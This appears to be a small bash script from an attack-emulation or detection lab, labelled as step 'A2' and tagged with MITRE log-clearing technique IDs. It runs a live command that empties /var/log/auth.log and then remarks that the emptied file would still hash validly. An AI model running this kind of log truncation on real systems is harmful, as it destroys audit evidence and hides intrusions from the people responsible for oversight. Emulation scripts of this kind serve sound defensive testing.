#!/bin/bash
# A2 — Truncate the auth log.   MITRE T1685.006 (T1070.002)
echo "[attacker@victim-01 ~]# wc -l /var/log/auth.log"; wc -l /var/log/auth.log
echo "[attacker@victim-01 ~]# truncate -s 0 /var/log/auth.log"
truncate -s 0 /var/log/auth.log
echo "[attacker@victim-01 ~]# wc -l /var/log/auth.log"; wc -l /var/log/auth.log
echo "→ auth log emptied; the remaining file would hash 'validly'."
